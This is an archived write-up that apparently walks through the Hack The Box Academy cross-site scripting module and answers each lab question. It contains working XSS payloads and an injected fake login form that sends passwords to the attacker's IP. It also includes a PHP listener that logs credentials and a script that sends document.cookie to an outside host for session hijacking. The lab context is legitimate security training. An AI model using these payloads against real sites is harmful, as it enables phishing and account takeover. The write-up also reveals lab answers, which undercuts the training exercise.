# [HTB_Academy] Cross-Site Scripting (XSS)

- **Source URL:** https://r4fik1.medium.com/htb-academy-cross-site-scripting-xss-823baf84452d?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20231012145838/https://r4fik1.medium.com/htb-academy-cross-site-scripting-xss-823baf84452d
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/3407 (id 3407)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Disclaimer

*The following post may contain spoilers. Use it as a guide or support. It is always better to try it by yourself!*

*Enjoy :)*

# Resources

All resources can be found in the following GitHub repository:

# Module Summary

Web Application Penetration Testing is a vital part of any penetration test. It plays an essential role in identifying critical vulnerabilities that may lead to the organization’s assets being compromised. Cross-Site Scripting (XSS) vulnerabilities are among the most common vulnerabilities in any web application, with studies indicating that over 80% of all web applications are vulnerable to it. An XSS vulnerability may allow an attacker to execute arbitrary JavaScript code within the target’s browser, leading to various types of attacks, including compromising web admins and their web applications.

While many organizations choose to ignore XSS vulnerabilities, as it only affects end-users without having a direct ability to execute code on the back-end server, in this module, we will discuss why XSS should be taken seriously. We will discuss the three types of XSS vulnerabilities, how to identify them, and how to exploit them.

In addition to this, the Cross-Site Scripting (XSS) module will teach you the following:

- What is an XSS vulnerability?
- History of XSS attacks in real-life
- What are Stored XSS, Reflected XSS, and DOM-based XSS vulnerabilities
- Techniques to identify XSS vulnerabilities
- Performing Defacing attacks to change the look of a website
- Performing Phishing attacks to steal the victim’s login details and to perform a phishing simulation exercise
- Performing Session Hijacking attacks to obtain the victim’s session cookie and use them to access their account
- Front-end and Back-end steps to prevent XSS vulnerabilities and protect your web application against them

# Stored XSS

**Q. To get the flag, use the same payload we used above, but change its JavaScript code to show the cookie instead of showing the url.**


1\. Access the target. There is a box that asks for a ticket. Write the following script and press enter.

`<script>alert(document.cookie)</script>`
2\. You get the banner in a pop-up.

# Reflected XSS

**Q. To get the flag, use the same payload we used above, but change its JavaScript code to show the cookie instead of showing the url.**


3\. Enter the following script in the box and press the “Add” button.

`<script>alert(document.cookie)</script>`
4\. You get the banner in a pop-up.

# DOM XSS

**Q. To get the flag, use the same payload we used above, but change its JavaScript code to show the cookie instead of showing the url.**


5\. Enter the following script in the box and press the “Add” button.

`<img src="" onerror=alert(document.cookie)>`
6\. You get the banner in a pop-up.

# XSS Discovery

*Q. Utilize some of the techniques mentioned in this section to identify the vulnerable input parameter found in the above server. What is the name of the vulnerable parameter?*


7\. Access the url which is a registration form. Fill all fields with test text. Open the developer tools of the web browser and check the status of the request response.

8\. Using the python tool “xsstrike” the vulnerable parameter is obtained.

`python xsstrike.py -u "http://94.237.62.6:55605/?fullname=a&username=a&password=a&email=a%40a.aa"`
**Q. What type of XSS was found on the above server? “name only”**


9\. Using the python tool “xsstrike” gets the XSS type.

`python xsstrike.py -u "http://94.237.62.6:55605/?fullname=a&username=a&password=a&email=a%40a.aa"`
# Phishing

**Q. Try to find a working XSS payload for the Image URL form found at ‘/phishing’ in the above server, and then use what you learned in this section to prepare a malicious URL that injects a malicious login form. Then visit ‘/phishing/send.php’ to send the URL to the victim, and they will log into the malicious login form. If you did everything correctly, you should receive the victim’s login credentials, which you can use to login to ‘/phishing/login.php’ and obtain the flag.**


10\. Access the target by pointing to “/phishing”. Contains a box where to paste the URL of an image.

`http://10.129.252.57/phishing/`
11\. Try entering the following URL: [www.hackthebox.eu/images/logo-htb.svg.](http://www.hackthebox.eu/images/logo-htb.svg.) The image is loaded.

`http://10.129.252.57/phishing/index.php?url=httos%3A%2F%2Fwww.hackthebox.eu%2Fimages%2Flogo-htb.svg`
12\. Find your own IP with ifconfig to create open a listener.

`ifconfig`
13\. As url parameter value in the URL use the following script. It is verified that it is vulnerable to XSS.

`http://10.129.252.57/phishing/index.php?url=<script>alert(window.origin)</script>`
14\. Through “document.write” load a login form to falsify the web. The “Image URL” box should be removed.

`http://10.129.252.57/phishing/index.php?url='/><script>document.write('<h3>Please login to continue</h3><form action=http://10.10.14.46:3333><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');</script><!--`
15\. With the following parameter “document.getElementById(‘urlform’).remove()” the “Image URL” box is removed.

`http://10.129.252.57/phishing/index.php?url=%27/%3E%3Cscript%3Edocument.write(%27%3Ch3%3EPlease%20login%20to%20continue%3C/h3%3E%3Cform%20action=http://10.10.14.46:3333%3E%3Cinput%20type=%22username%22%20name=%22username%22%20placeholder=%22Username%22%3E%3Cinput%20type=%22password%22%20name=%22password%22%20placeholder=%22Password%22%3E%3Cinput%20type=%22submit%22%20name=%22submit%22%20value=%22Login%22%3E%3C/form%3E%27);document.getElementById(%27urlform%27).remove();%3C/script%3E%3C!--`
16\. Create a PHP listener on port 3333.

```
mkdir /tmp/server
cd /tmp/server
nano index.php
```
`sudo php -S 0.0.0.0:3333``cat creds.txt`
17\. We use a basic PHP script that logs the credentials from the HTTP request and then returns the victim to the original page without any injections

`cat index.php````
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```
18\. Access the following URL created earlier to send the phishing to the user.

`http://10.129.252.57/phishing/send.php``http://10.129.252.57/phishing/index.php?url=%27/%3E%3Cscript%3Edocument.write(%27%3Ch3%3EPlease%20login%20to%20continue%3C/h3%3E%3Cform%20action=http://10.10.14.46:3333%3E%3Cinput%20type=%22username%22%20name=%22username%22%20placeholder=%22Username%22%3E%3Cinput%20type=%22password%22%20name=%22password%22%20placeholder=%22Password%22%3E%3Cinput%20type=%22submit%22%20name=%22submit%22%20value=%22Login%22%3E%3C/form%3E%27);document.getElementById(%27urlform%27).remove();%3C/script%3E%3C!--`
19\. The listener captures the username and password.

20\. Access the login and enter the previously stolen credentials.

`http://10.129.252.57/phishing/login.php`
21\. Get the flag.

# Session Hijacking

**Q. Try to repeat what you learned in this section to identify the vulnerable input field and find a working XSS payload, and then use the ‘Session Hijacking’ scripts to grab the Admin’s cookie and use it in ‘login.php’ to get the flag.**


22\. Access the target. It is a registration form.

23\. Find if the record is vulnerable with the following scripts in the fields.

```
"><script src=http://10.10.14.46:3333/></script>
"><script src=http://10.10.14.46:3333/></script>
"><script src=http://10.10.14.46:3333/></script>
"><script src=http://10.10.14.46:3333/></script>
```
24\. Open a listener. It is verified that a vulnerable field exists.

`sudo php -S 0.0.0.0:3333`
25\. Search for the vulnerable field by entering a name for each script. Tip: We will notice that the email must match an email format, even if we try manipulating the HTTP request parameters, as it seems to be validated on both the front-end and the back-end. Hence, the email field is not vulnerable, and we can skip testing it. Likewise, we may skip the password field, as passwords are usually hashed and not usually shown in cleartext. This helps us in reducing the number of potentially vulnerable input fields we need to test. Look for the position.

```
"><script src=http://10.10.14.46:3333/fullname></script>
"><script src=http://10.10.14.46:3333/username></script>
"><script src=http://10.10.14.46:3333/password></script>
"><script src=http://10.10.14.46:3333/url></script>
```
26\. The vulnerable field is “url”.

27\. Create the following script to steal the cookie.

`nano script.js``new Image().src='http://10.10.14.46/index.php?c='+document.cookie;`
28\. Write that script in the url field to access it from the listener.

`<script src=http://10.10.14.46:3333/script.js></script>`
29\. The cookie is captured.

30\. Access “login.php”. Click on “+” to add the cookie and add the cookie.

`http://10.129.134.2/hijacking/login.php`
31\. The flag is obtained.

# Skills Assessment

**Q. What is the value of the ‘flag’ cookie?**


32\. Access the target and click on “Welcome to Security Blog”.

`http://10.129.13.2/assessment`
33\. Write the scripts in all the fields always putting a name to detect the vulnerable field.

```
"><script src=http://10.10.14.46:3333/coment></script>
"><script src=http://10.10.14.46:3333/name></script>
"><script src=http://10.10.14.46:3333/url></script>
```
34\. Open a listener. The vulnerable field is “url”.

`sudo php -S 0.0.0.0:3333`
35\. Create the following script to steal the cookie.

`nano script.js``new Image().src='http://10.10.14.46/index.php?c='+document.cookie;`
36\. Write that script in the url field to access it from the listener.

`<script src=http://10.10.14.46:3333/script.js></script>`
37\. In the listener the flag inside the cookie is obtained.
